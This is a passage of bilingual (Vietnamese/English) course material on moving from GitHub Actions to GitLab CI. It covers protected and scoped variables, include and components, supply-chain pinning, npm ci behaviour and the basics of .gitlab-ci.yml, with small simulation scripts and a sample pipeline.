<p>Ở GitHub, bí mật chỉ tới được bước khi bạn khai nó, thường bằng <code>env:</code> hoặc <code>with:</code>. Ở GitLab, biến đặt tại <strong>Settings → CI/CD → Variables</strong> mặc định thành biến môi trường của <em>mọi job</em>. Tiện, nhưng một script lạ trong job test cũng đọc được. Hai thiết lập đầu tiên cần biết:</p>
<ul>
<li><strong>Protected</strong> (được bảo vệ): biến chỉ có ở pipeline chạy trên nhánh hoặc tag được bảo vệ. Giống chìa khoá chỉ đưa cho ca trực production.</li>
<li><strong>Environment scope</strong> (phạm vi môi trường): biến chỉ tới job khai đúng <code>environment</code>.</li>
</ul>
<p>Hai khái niệm vừa dùng. <strong>Nhánh được bảo vệ</strong> đặt ở <strong>Settings → Repository → Branch rules</strong> (bản GitLab cũ hơn ghi là Protected branches): nó hạn chế ai được push và merge vào nhánh đó; nhánh mặc định thường được bảo vệ sẵn. <strong><code>environment: production</code></strong> là một nhãn trong job, cho biết job deploy vào đâu (học ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-2-environments">bài 8.2</a>).</p>
<div class="callout danger"><p><strong>Environment scope không tự chặn được ai.</strong> Nó chỉ giúp job nhận đúng biến. Nếu biến không protected, người sửa được <code>.gitlab-ci.yml</code> trên một nhánh bất kỳ chỉ cần ghi <code>environment: production</code> là job của họ nhận biến. Muốn chặn thì phải kèm <strong>Protected</strong> và nhánh được bảo vệ.</p></div>
<p>Mô phỏng dưới đây có ba biến giả và ba job:</p>
<pre><code class="language-javascript">// MÔ PHỎNG: một job nhìn thấy biến nào. Giá trị đều là GIẢ.
console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/variables');
const khoBien = [
  { ten: 'API_URL', protected: false, scope: '*' },
  { ten: 'DEPLOY_KEY', protected: true, scope: '*' },
  { ten: 'DB_PASSWORD', protected: true, scope: 'production' },
];
// Giữ hai quy tắc: protected chỉ tới nhánh/tag được bảo vệ; scope khớp environment của job
const thay = (job) =&gt; khoBien
  .filter((b) =&gt; !b.protected || job.nhanhBaoVe)
  .filter((b) =&gt; b.scope === '*' || b.scope === job.environment)
  .map((b) =&gt; b.ten);

for (const job of [
  { ten: 'test trên nhánh feature/x', nhanhBaoVe: false },
  { ten: 'test trên main (bảo vệ)', nhanhBaoVe: true },
  { ten: 'deploy production trên main', nhanhBaoVe: true, environment: 'production' },
]) {
  console.log(&#96;&#36;{job.ten.padEnd(29)}-&gt; &#36;{thay(job).join(', ')}&#96;);
}</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/variables
test trên nhánh feature/x    -&gt; API_URL
test trên main (bảo vệ)      -&gt; API_URL, DEPLOY_KEY
deploy production trên main  -&gt; API_URL, DEPLOY_KEY, DB_PASSWORD</div>
<p>Đọc dòng giữa: job <em>test</em> trên <code>main</code> vẫn thấy <code>DEPLOY_KEY</code>, vì biến này protected nhưng scope là <code>*</code>. Protected lọc theo nhánh, không phân biệt job test với job deploy.</p>
<p>Mô phỏng bỏ qua biến cấp group/instance, ký tự đại diện trong scope và thứ tự ưu tiên. Che giá trị trong log (<em>masked</em>) có điều kiện và giới hạn riêng, học ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-4-bien">bài 7.4</a>.</p>
<p>Tên biến có sẵn cũng đổi:</p>
<table>
<thead><tr><th>GitHub Actions</th><th>GitLab CI</th><th>Ghi nhớ</th></tr></thead>
<tbody>
<tr><td><code>GITHUB_SHA</code></td><td><code>CI_COMMIT_SHA</code></td><td>Mã commit. Bản 8 ký tự: <code>CI_COMMIT_SHORT_SHA</code>.</td></tr>
<tr><td><code>GITHUB_REF_NAME</code></td><td><code>CI_COMMIT_REF_NAME</code></td><td>Tên nhánh hoặc tag.</td></tr>
<tr><td><code>github.event_name</code></td><td><code>CI_PIPELINE_SOURCE</code></td><td>Vì sao pipeline được tạo.</td></tr>
<tr><td><code>GITHUB_WORKSPACE</code></td><td><code>CI_PROJECT_DIR</code></td><td>Thư mục chứa mã.</td></tr>
<tr><td><code>GITHUB_TOKEN</code></td><td><code>CI_JOB_TOKEN</code></td><td>Mã thông hành của job; quyền không giống nhau.</td></tr>
<tr><td><code>GITHUB_RUN_NUMBER</code></td><td><code>CI_PIPELINE_IID</code></td><td>Số thứ tự trong project (gần tương đương).</td></tr>
</tbody>
</table>
<div class="callout warn"><p><strong><code>CI_COMMIT_BRANCH</code> không phải lúc nào cũng có:</strong> nó vắng trong pipeline của merge request (yêu cầu gộp nhánh, như pull request) và pipeline của tag. Điều kiện viết dựa vào nó sẽ im lặng không khớp.</p></div>

<h3>Merge request không tự có pipeline riêng</h3>
<p>Workflow có <code>on: pull_request</code> thì chạy cho pull request. GitLab muốn pipeline cho merge request thì tệp <em>phải có</em> cấu hình cho phép job hoặc pipeline chạy với sự kiện merge request. Cách rõ ràng và nên dùng là <code>rules</code> hoặc <code>workflow:rules</code> với <code>CI_PIPELINE_SOURCE == "merge_request_event"</code>. Không viết gì, bạn chỉ có pipeline của nhánh và tag. Viết sai thì dễ ra hai pipeline cho một lần push; cách tránh nằm ở bài 6.4.</p>

<h3>Không gọi action: include, template, component</h3>
<p>Bên GitHub, chỗ khó thì bạn tìm action trên Marketplace rồi <code>uses:</code> như một <em>bước</em>. GitLab đi hướng khác: <code>include</code> kéo thêm <em>cấu hình</em> từ nơi khác và trộn vào tệp của bạn. Thứ được thêm là job và thiết lập, không phải một bước nằm giữa các lệnh của bạn.</p>
<p>Liên tưởng: action giống mua một món phụ tùng gắn vào dây chuyền; include giống photo thêm vài trang quy trình của công ty kẹp vào kế hoạch ngày.</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">include:local / include:project</div><div class="lz-nsub">Tệp trong cùng repo, hoặc trong project khác của công ty (ghim bằng ref).</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">include:template / include:remote</div><div class="lz-nsub">Mẫu GitLab cung cấp sẵn, hoặc tệp tải từ một URL.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">include:component</div><div class="lz-nsub">Component: khối cấu hình dùng lại, có phiên bản và nhận inputs (tham số).</div></div></div>
</div>
<p>GitLab có <strong>CI/CD Catalog</strong> (danh mục các project đã xuất bản component) để tìm đồ dùng lại. Nó gần Marketplace về mục đích, nhưng món lấy về vẫn là cấu hình pipeline. Một đoạn ví dụ, tên project là giả:</p>
<pre><code class="language-yaml">include:
  - local: /ci/lint.yml
  - project: nhom-nen-tang/ci-templates
    ref: v1.4.0
    file: /node/test.yml
  - component: $CI_SERVER_FQDN/nhom-nen-tang/ci-components/node-smoke@1.0.0
    inputs:
      stage: smoke</code></pre>
<p>(Đoạn này không chạy trong bài — cần GitLab và các project đó thật; chỉ cú pháp YAML được đọc lại bằng js-yaml.) Component ghim được bằng commit SHA, tag, tên nhánh, hoặc <code>~latest</code>. Cơ chế trộn, <code>extends</code> và anchor ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-3-tai-su-dung">bài 7.3</a>; ý "dùng lại" bên GitHub là <a href="/courses/github-actions/learn?lessonSlug=ga-12-1-reusable-workflow">reusable workflow</a>.</p>
<div class="callout danger"><p><strong>Góc kẻ xấu.</strong> Cấu hình kéo từ ngoài vào sẽ chạy cùng bí mật của bạn. Tháng 3/2025, action phổ biến <code>tj-actions/changed-files</code> bị chèn mã làm lộ bí mật ra log CI (CVE-2025-30066). Đó là chuyện bên GitHub, nhưng bài học giống hệt cho <code>include:remote</code> hay component trỏ <code>~latest</code>: ai đổi được nội dung ở đầu kia là đổi được pipeline của bạn. Phòng: chỉ lấy từ nguồn tin được, ghim bản cụ thể (SHA chắc nhất), đọc nội dung trước khi nâng.</p></div>

<h3>Kiểm cú pháp trước khi push</h3>
<pre><code class="language-javascript">// Kiểm cú pháp các tệp của bài: actionlint, js-yaml, shellcheck.
import fs from 'node:fs';
import { execFileSync } from 'node:child_process';
import yaml from 'js-yaml';

execFileSync('actionlint', ['ci.yml']);
console.log('actionlint ci.yml: không có lỗi');
for (const t of ['port-voi.gitlab-ci.yml', '.gitlab-ci.yml', 'vi-du-include.yml', 'vi-du-chuyen-job.yml']) {
  console.log(&#96;js-yaml &#36;{t}: &#36;{Object.keys(yaml.load(fs.readFileSync(t, 'utf8'))).join(', ')}&#96;);
}
execFileSync('shellcheck', ['02-shell.sh']);
console.log('shellcheck 02-shell.sh: không có lỗi');</code></pre>
<div class="out">actionlint ci.yml: không có lỗi
js-yaml port-voi.gitlab-ci.yml: default, test, smoke, notify
js-yaml .gitlab-ci.yml: stages, default, variables, test, smoke, notify
js-yaml vi-du-include.yml: include
js-yaml vi-du-chuyen-job.yml: stages, build, audit, deploy, notify_failure
shellcheck 02-shell.sh: không có lỗi</div>
<p>js-yaml chỉ chứng minh tệp là YAML đọc được. Nó <em>không</em> biết khoá GitLab nào đúng hay sai. Việc đó là của CI Lint trên GitLab (bài 6.2).</p>
<p>Giờ chạy bản đã sửa trên project GitLab.com và runner tại máy của bạn (dựng ở bài 0.1):</p>
<pre><code class="language-bash">cd jgc-lab/labflow
git switch -c thu-6-1
cp ../b61/.gitlab-ci.yml .gitlab-ci.yml
git commit -am "ci: them stage notify, giu smoke.log"
git push origin thu-6-1      <span class="tok-comment"># remote đã đặt ở bài 0.1; kiểm bằng git remote -v</span></code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có GitLab Runner) — trên máy bạn, cần thấy:</strong> ở Build → Pipelines có một pipeline mới với ba cột test, smoke, notify; cột sau chỉ chạy khi cột trước xanh; job <code>smoke</code> cho tải <code>smoke.log</code>; log của <code>notify</code> cho thấy nó tải artifact của <code>smoke</code> trước khi chạy lệnh. <strong>Đạt khi:</strong> ba job xanh và <code>smoke.log</code> có dòng <code>SMOKE OK</code>. Job kẹt <em>pending</em> thì kiểm tag <code>jgc-lab</code> và trạng thái runner.</p></div>

<h3>cuongthai.com: khi nào KHÔNG cần đổi</h3>
<div class="note-ct"><p>cuongthai.com dùng GitHub Actions cho lint và typecheck, còn deploy chạy bằng script <code>deploy-nha.sh</code>. Bí mật nằm trong tệp <code>.env</code> trên VPS. Mã đã ở GitHub, nên chuyển sang GitLab CI lúc này không giải quyết việc gì đang đau; một VPS cộng script vẫn đủ. GitLab CI đáng học và đáng dùng khi mã nằm trên GitLab (khách hàng hoặc công ty yêu cầu), cần tự host, hoặc muốn registry và môi trường deploy cùng một chỗ với mã.</p></div>
<p>Một điều đem theo được: hai lần deploy đua nhau ngày 03/07 và 06/07/2026 cho thấy đổi nền CI không tự sửa chuyện thứ tự. Ở đâu cũng phải khai rõ cái gì chờ cái gì, và chỉ cho một deploy chạy một lúc: trên GitHub Actions là <code>concurrency</code>, trên GitLab CI là <code>resource_group</code> (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-2-environments">bài 8.2</a>).</p>

<h3>Ở công ty làm thế nào</h3>
<ul>
<li><code>.gitlab-ci.yml</code> nằm trong repo, sửa qua merge request và được review như mã.</li>
<li>Phần dùng chung nằm ở project template hoặc component riêng, được các repo ghim theo phiên bản.</li>
<li>Bí mật production là biến protected, gắn phạm vi môi trường; runner deploy production tách khỏi runner chạy test.</li>
<li>Việc intern hay được giao: sửa pipeline đỏ, thêm một job quét, chuyển một workflow hay Jenkinsfile sang <code>.gitlab-ci.yml</code>. Việc đầu tiên nên làm là mở tệp, tìm <code>include</code> và đọc cả các tệp được kéo vào, vì job đỏ có thể không nằm trong repo của bạn.</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<p><strong>Intern/fresher — "stages và needs khác nhau thế nào?"</strong> Trả lời mẫu: stages chia pipeline thành chặng; job cùng chặng chạy song song, chặng sau chờ cả chặng trước. needs cho một job chạy ngay khi đúng những job nó cần đã xong. <em>Hỏi tiếp:</em> "Không ghi stage thì job vào đâu?" (vào <code>test</code>). <em>Lỗi hay gặp:</em> bảo job chạy theo thứ tự viết trong tệp.</p>
<p><strong>Intern/fresher — "Chuyển workflow GitHub Actions sang GitLab, bạn để ý gì?"</strong> Trả lời mẫu: thứ tự (needs thành stages), không cần checkout, setup-node thành image, artifact tự tải ở stage sau, script chung một shell, tên biến đổi, merge request cần cấu hình riêng (nên dùng rules). <em>Hỏi tiếp:</em> "Vì sao bước đang xanh lại có thể đỏ?" (pipefail). <em>Lỗi hay gặp:</em> "chỉ đổi cú pháp YAML".</p>
<p><strong>1–2 năm — "GitLab không gọi action, vậy tái sử dụng thế nào?"</strong> Trả lời mẫu: include (local, project, remote, template, component), kèm extends; component có phiên bản và inputs. <em>Hỏi tiếp:</em> "Vì sao ghim phiên bản?" (nội dung đầu kia đổi thì pipeline đổi theo mà không ai review). <em>Lỗi hay gặp:</em> nói component là một bước nằm trong job.</p>
<p><strong>3 năm trở lên — "Làm sao để job test không đọc được bí mật production?"</strong> Trả lời mẫu: biến protected, phạm vi môi trường, nhánh bảo vệ, runner riêng cho production, ưu tiên token ngắn hạn thay vì khoá dài hạn. Nói rõ thêm: environment scope chỉ chọn đúng biến, thứ chặn là Protected cùng nhánh được bảo vệ. <em>Hỏi tiếp:</em> "Chỉ bật masked đủ chưa?" (chưa, che log không ngăn job gửi giá trị đi nơi khác). <em>Lỗi hay gặp:</em> coi "không in ra log" là đã an toàn.</p>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Tạo <code>jgc-lab/b61</code>, lưu <code>port-voi.gitlab-ci.yml</code>, <code>.gitlab-ci.yml</code> và <code>01-ke-hoach.mjs</code>, chạy hai lệnh <code>node</code> ở trên.</li>
<li>Thêm <code>dependencies: []</code> vào job <code>notify</code> trong <code>.gitlab-ci.yml</code>, chạy lại và đọc dòng của <code>notify</code>. Đọc xong thì xoá dòng <code>dependencies: []</code>.</li>
<li>Xoá dòng <code>stage: notify</code> của job <code>notify</code>, chạy lại. Đoán trước nó nhảy vào stage nào, rồi so. Làm xong thì trả dòng đó lại.</li>
<li>Chạy <code>02-shell.sh</code>, rồi đổi <code>false | cat</code> ở dòng <code>bash -e</code> thành <code>false</code> đứng một mình và giải thích kết quả.</li>
<li>Nếu đã có runner: push nhánh <code>thu-6-1</code> như phần trên.</li>
</ol>
<p><strong>Đạt khi:</strong> bước 2 in <code>notify &lt;- không có gì</code>; bước 3 in <code>stage test: test + notify</code>; bước 4 dòng "bash -e: đi tiếp" biến mất và mã thoát là 1, và bạn nói được vì <code>-e</code> dừng ngay ở lệnh hỏng.</p></div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">pipeline (dây chuyền)</span><span class="v">Một lần chạy toàn bộ job sinh ra từ tệp cấu hình cho một sự kiện.</span></div>
<div class="kv"><span class="k">stage (chặng)</span><span class="v">Nhóm job chạy song song; chặng sau chờ chặng trước.</span></div>
<div class="kv"><span class="k">script (kịch bản lệnh)</span><span class="v">Danh sách lệnh bắt buộc của job thường.</span></div>
<div class="kv"><span class="k">runner (máy nhận việc)</span><span class="v">Chương trình hỏi GitLab xin job rồi chạy.</span></div>
<div class="kv"><span class="k">artifact (tệp kết quả)</span><span class="v">Tệp job giữ lại cho job sau hoặc cho người tải.</span></div>
<div class="kv"><span class="k">include (kéo thêm cấu hình)</span><span class="v">Trộn tệp cấu hình khác vào pipeline.</span></div>
<div class="kv"><span class="k">component (khối cấu hình dùng lại)</span><span class="v">Cấu hình pipeline có phiên bản, nhận tham số.</span></div>
<div class="kv"><span class="k">protected variable (biến được bảo vệ)</span><span class="v">Chỉ có ở pipeline của nhánh hoặc tag được bảo vệ.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>workflow thành <code>.gitlab-ci.yml</code>, job vẫn là job, runner vẫn là runner, <code>runs-on</code> thành <code>tags</code>.</li>
<li>Thứ tự mặc định đi theo <code>stages</code>; job không ghi stage rơi vào <code>test</code>.</li>
<li>Stage sau tự tải artifact của stage trước, trừ khi bạn thu hẹp bằng <code>dependencies</code> hoặc <code>needs</code>.</li>
<li><code>before_script</code> và <code>script</code> chung một shell, <code>after_script</code> tách riêng; runner bật <code>pipefail</code> nếu shell hỗ trợ.</li>
<li>Biến của project mặc định tới mọi job, nên bí mật cần protected và phạm vi môi trường.</li>
<li>Tái sử dụng bằng <code>include</code> và component, ghim phiên bản như ghim action.</li>
</ul>

<a class="link-card" href="https://docs.gitlab.com/ci/migration/github_actions/" target="_blank" rel="noopener">
  <span class="lc-ico">🔁</span>
  <span class="lc-body"><span class="lc-title">GitLab — Migrate from GitHub Actions</span><span class="lc-sub">Bảng đối chiếu chính thức; đọc để kiểm lại bản port của mình.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/yaml/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">GitLab — CI/CD YAML syntax reference</span><span class="lc-sub">Tra từng khoá: stages, needs, dependencies, include.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/variables/" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">GitLab — CI/CD variables</span><span class="lc-sub">Biến protected, phạm vi môi trường, và ngữ cảnh shell của script.</span></span>
</a>
<a class="link-card" href="https://github.com/advisories/GHSA-mrrh-fwg8-r2c3" target="_blank" rel="noopener">
  <span class="lc-ico">🛡</span>
  <span class="lc-body"><span class="lc-title">GitHub Advisory — CVE-2025-30066</span><span class="lc-sub">Sự cố tj-actions/changed-files: vì sao phải ghim thứ kéo từ ngoài vào.</span></span>
</a>
<p>Học tiếp khái niệm CI/CD ở khoá <a href="/courses/github-actions">GitHub Actions</a>.</p>
</div>
`,
    },
    {
      title: "6.2 — .gitlab-ci.yml: jobs, stages, script, image|||6.2 — .gitlab-ci.yml: job, stage, script, image",
      slug: "jgc-6-2-gitlab-ci-yml",
      type: "LESSON",
      isFreePreview: true,
      description: "Viết job GitLab đầu tiên chạy npm ci và test, hiểu default, image, before_script, after_script và soát tệp bằng CI Lint, pipeline editor.",
      content: `${SL('jgc-06-2')}
<div class="ml-en">
<span class="eyebrow">Chapter 6 · Lesson 6.2 · .gitlab-ci.yml</span>
<h2>A GitLab job is just an image, a few shell commands and an exit code</h2>
<p class="lead">This lesson answers: how do you write a <code>.gitlab-ci.yml</code> so that the first job runs <code>npm ci</code> and the tests, and why does it behave that way. Afterwards you can read <code>default</code>, <code>image</code>, <code>script</code>, <code>before_script</code> and <code>after_script</code>, and check the file before pushing.</p>

<p>A first-week scene on an outsourcing project: your mentor hands you a Node repository on GitLab and says "add a test job, do not break the existing pipeline". To do that you need three facts: where the job gets its machine, which shell runs the commands, and what turns the job red.</p>

<div class="callout ok"><p>↪ Already covered in <a href="/courses/github-actions/learn?lessonSlug=ga-1-1-la-yaml">GitHub Actions 1.1 — It is YAML, and the traps live there</a> and <a href="/courses/github-actions/learn?lessonSlug=ga-2-4-buoc-ma-thoat">2.4 — Steps and exit codes</a>: YAML (an indentation-based configuration format) guesses data types from how you write, and a command returning a non-zero exit code (the number that reports success or failure) turns things red.</p></div>
<p><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-1-neu-da-hoc-gha">Lesson 6.1</a> put GitLab CI next to GitHub Actions. This lesson walks through the keywords of <code>.gitlab-ci.yml</code> itself.</p>

<p>You need: the <code>labflow</code> project on GitLab.com, a runner tagged <code>jgc-lab</code>, the <code>jgc-lab</code> folder with <code>js-yaml</code> installed (built in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">lesson 0.1</a>), and Node 22 or newer.</p>

<h3>Analogy: a work slip for a casual worker</h3>
<p>Each <strong>job</strong> is one slip of paper. It says which toolkit is needed (<code>image</code>, a container image, i.e. a machine mould with tools pre-installed), what to do first (<code>before_script</code>), the main work (<code>script</code>) and what to tidy up afterwards (<code>after_script</code>). The <strong>runner</strong> (the program that picks up work) is the casual worker who reads the slip and does it. At the end they report only one thing: done or failed.</p>
<p><code>default</code> is the house rules pinned on the workshop door. A slip that says nothing about an item follows the rules. A slip with its own entry follows the slip.</p>

<h3>The map of a .gitlab-ci.yml file</h3>
<p>The file sits at the repository root. Top-level keys come in two kinds: <strong>global keywords</strong> (settings for the whole pipeline, meaning one run of the entire line) and <strong>job names</strong>. There is no <code>jobs:</code> parent key.</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">stages</span><span class="lz-v">Ordered list of stages. If omitted: .pre, build, test, deploy, .post.</span></div>
<div class="lz-layer"><span class="lz-k">default</span><span class="lz-v">Default values for every job: image, tags, before_script, after_script, cache, services, artifacts, retry…</span></div>
<div class="lz-layer"><span class="lz-k">variables · include · workflow</span><span class="lz-v">Shared variables; pull in more configuration; decide whether a pipeline is created.</span></div>
<div class="lz-layer"><span class="lz-k">test, smoke, … (jobs)</span><span class="lz-v">Every other key. A normal job must have script (a trigger job uses trigger).</span></div>
<div class="lz-layer"><span class="lz-k">.name-starting-with-a-dot</span><span class="lz-v">Hidden job: GitLab does not run it; it serves as a template to reuse (lesson 7.3).</span></div>
</div>
<p><strong>How stages run.</strong> <code>stages</code> sets the order, and each job picks its stage with <code>stage:</code>. A hypothetical example: <code>stages: [test, deploy]</code>, jobs <code>lint</code> and <code>unit</code> in stage <code>test</code>, job <code>len-may</code> (release) in stage <code>deploy</code>:</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">stage test</span><span class="lz-t">lint and unit</span><span class="lz-d">Same stage, so they can run in parallel if the runner has free slots. With concurrent = 1 (the maximum number of jobs at once) on your only runner, they run one after the other.</span></div>
<div class="lz-step"><span class="lz-k">gate between stages</span><span class="lz-t">every earlier job must finish and succeed</span><span class="lz-d">If lint fails, unit keeps running, but by default len-may does not start.</span></div>
<div class="lz-step"><span class="lz-k">stage deploy</span><span class="lz-t">len-may</span><span class="lz-d">Starts only after the gate.</span></div>
</div>
<p>That is the default, with exceptions. A failed job with <code>allow_failure: true</code> (allowed to fail) does not block the next stage. A job with a different <code>when</code> or <code>rules</code> may follow other rules, for example <code>when: always</code> runs even when an earlier stage is red. And <code>needs</code> lets a job ignore stage order and start as soon as the jobs it needs have finished (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-1-needs-dag">lesson 7.1</a>).</p>

<p>Naming rules worth remembering:</p>
<ul>
<li>Do not name a job <code>image</code>, <code>services</code>, <code>stages</code>, <code>before_script</code>, <code>after_script</code>, <code>variables</code>, <code>cache</code> or <code>include</code>. Those names already mean something.</li>
<li>A job name is at most 255 characters.</li>
<li>Two jobs with the same name in one file: per the documentation, only one is added to the pipeline and it is hard to predict which.</li>
<li>A pipeline with jobs only in <code>.pre</code> or <code>.post</code> does not run. At least one job must be in another stage.</li>
</ul>

<h3>First job: npm ci needs a lockfile</h3>
<p><code>npm ci</code> is the dependency install meant for CI: it installs <em>exactly</em> what the <strong>lockfile</strong> says (<code>package-lock.json</code>, which records the exact version of every package). <code>npm install</code> is allowed to change the lockfile. In CI you want "exactly what was reviewed", so use <code>npm ci</code>.</p>
<p>The LabFlow repository from lesson 0.1 has no dependencies and no lockfile. Write <code>npm ci</code> right away and the job goes red. Do not take our word for it: <code>01-npm-ci.mjs</code> runs a real <code>npm ci</code> in a temporary folder without downloading anything (on Windows, run it inside WSL, the Linux environment on Windows):</p>
<pre><code class="language-javascript">// REAL npm ci in a temporary folder, --offline, nothing downloaded from the network.
import fs from 'node:fs';
import path from 'node:path';
import { spawnSync, execFileSync } from 'node:child_process';

const goc = fs.mkdtempSync(path.join(process.cwd(), 'tam-npm-'));
const ghi = (tep, du) =&gt; fs.writeFileSync(path.join(goc, tep), JSON.stringify(du, null, 2) + '&#92;n');
const goi = { name: 'labflow', version: '0.1.0', private: true };
const khoa = { name: 'labflow', version: '0.1.0', lockfileVersion: 3, requires: true,
  packages: { '': { name: 'labflow', version: '0.1.0' } } };

function chay(tieuDe) {
  const r = spawnSync('npm', ['ci', '--offline', '--no-audit', '--no-fund', '--cache', '.npm'],
    { cwd: goc, encoding: 'utf8' });
  console.log(&#96;== &#36;{tieuDe}&#96;);
  const dong = (r.stdout + r.stderr).split('&#92;n')
    .filter((d) =&gt; d &amp;&amp; !/log of this run|_logs/.test(d));
  console.log(dong.slice(0, 5).join('&#92;n'));
  console.log(&#96;mã thoát: &#36;{r.status}&#96;);
}

try {
  console.log(&#96;npm &#36;{execFileSync('npm', ['-v'], { encoding: 'utf8' }).trim()}&#96;);
  ghi('package.json', goi);
  chay('1. repo KHÔNG có package-lock.json');

  ghi('package-lock.json', khoa);
  fs.mkdirSync(path.join(goc, 'node_modules/rac-cu'), { recursive: true });
  chay('2. có lockfile khớp, còn sót node_modules/rac-cu');
  console.log(&#96;node_modules/rac-cu còn không: &#36;{fs.existsSync(path.join(goc, 'node_modules/rac-cu'))}&#96;);

  fs.mkdirSync(path.join(goc, 'thu-vien'));
  ghi('thu-vien/package.json', { name: 'thu-vien', version: '1.0.0' });
  ghi('package.json', { ...goi, dependencies: { 'thu-vien': 'file:./thu-vien' } });
  chay('3. thêm phụ thuộc vào package.json mà quên cập nhật lockfile');
} finally {
  fs.rmSync(goc, { recursive: true, force: true });
}</code></pre>
<p>Output measured on the authoring machine (macOS arm64, Node 26.8.1) — your version numbers and timings will differ. The strings are in Vietnamese because the program prints them that way:</p>
<div class="out">npm 11.19.0
== 1. repo KHÔNG có package-lock.json
npm error code EUSAGE
npm error
npm error The &#96;npm ci&#96; command can only install with an existing package-lock.json or
npm error npm-shrinkwrap.json with lockfileVersion &gt;= 1. Run an install with npm@5 or
npm error later to generate a package-lock.json file, then try again.
mã thoát: 1
== 2. có lockfile khớp, còn sót node_modules/rac-cu
up to date in 129ms
mã thoát: 0
node_modules/rac-cu còn không: false
== 3. thêm phụ thuộc vào package.json mà quên cập nhật lockfile
npm error code EUSAGE
npm error
npm error &#96;npm ci&#96; can only install packages when your package.json and package-lock.json or npm-shrinkwrap.json are in sync. Please update your lock file with &#96;npm install&#96; before continuing.
npm error
npm error Missing: thu-vien@1.0.0 from lock file
mã thoát: 1</div>
<p>Three things to read off. Without a lockfile <code>npm ci</code> stops at once. With one, it deletes the old <code>node_modules</code> (the <code>rac-cu</code> folder disappears). And if the lockfile disagrees with <code>package.json</code> it refuses instead of fixing it. All three fail early, which is what we want.</p>
<p>So on your machine, create the lockfile and commit it:</p>
<pre><code class="language-bash">cd jgc-lab/labflow
git switch -c thu-6-2
npm install --package-lock-only     <span class="tok-comment"># only writes package-lock.json</span>
git add package-lock.json
git commit -m "chore: them lockfile cho npm ci"</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine is not allowed to run npm install) — on your machine you should see:</strong> a new <code>package-lock.json</code> at the repository root and a clean <code>git status</code> after committing. <strong>Done when:</strong> <code>npm ci</code> on your machine exits with code 0.</p></div>

<p>Now the CI file. Replace the whole <code>.gitlab-ci.yml</code> with:</p>
<pre><code class="language-yaml">stages: [test, smoke]

default:
  image: node:22
  tags: [jgc-lab]
  before_script:
    - node --version
    - npm --version

variables:
  PORT: "3000"

test:
  stage: test
  script:
    - npm ci
    - npm test
  after_script:
    - echo "job $CI_JOB_NAME ket thuc, trang thai $CI_JOB_STATUS"

smoke:
  stage: smoke
  script:
    - ./ci/smoke.sh</code></pre>
<p>Top to bottom: <code>stages</code> lists two stages, so <code>smoke</code> runs only after <code>test</code> is green. <code>default</code> tells every job to use the <code>node:22</code> image, to run only on a runner with the tag (a label for choosing runners) <code>jgc-lab</code>, and to print the Node and npm versions first. <code>variables</code> declares shared variables: each becomes an environment variable in every job, and here <code>smoke.sh</code> reads <code>PORT</code> to know which port the app should listen on. The <code>test</code> job installs and tests; its <code>after_script</code> prints a line using two variables you never declared. The <code>CI_</code> variables here are set by GitLab itself: <code>$CI_JOB_NAME</code> is the job's name (<code>test</code>), <code>$CI_JOB_STATUS</code> is the job's status (for example <code>success</code> or <code>failed</code>). The <code>smoke</code> job (a smoke test: start the app and call a few paths to see it is alive) calls the script you already have from lesson 0.1.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">runner takes the job</span><span class="lz-d">The tag jgc-lab matches. Until then the job is pending (waiting).</span></div>
<div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">create a container</span><span class="lz-d">Pull node:22 and start a fresh container for this job only.</span></div>
<div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">get the code</span><span class="lz-d">Fetch the repository at the right commit, plus artifacts (result files) of earlier stages if any.</span></div>
<div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">before_script + script</span><span class="lz-d">Joined into one script. The first failing command stops it and the job is red.</span></div>
<div class="lz-step"><span class="lz-k">Step 5</span><span class="lz-t">after_script, then report</span><span class="lz-d">A new shell for tidying up. The container is discarded, the log goes to GitLab.</span></div>
</div>
<p><strong>Each job gets a new container</strong> (with the docker executor, i.e. the way the runner runs jobs in containers). What <code>npm ci</code> installed in <code>test</code> is gone in <code>smoke</code>. LabFlow has no dependencies so <code>smoke</code> works straight away. In a real project every job that needs dependencies installs them again, or you use cache and artifacts (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-2-cache-artifacts">lesson 7.2</a>).</p>

<p>Before pushing, check that those very commands work. The authoring-machine program <code>06-labflow.mjs</code> reads the file above and runs each job's <code>before_script + script</code> with bash on a copy of LabFlow (no container, no runner, port changed to 20410):</p>
<div class="out">== job test (lệnh của before_script + script)
v26.8.1
11.19.0
up to date in 174ms
&gt; labflow@0.1.0 test
&gt; node --test
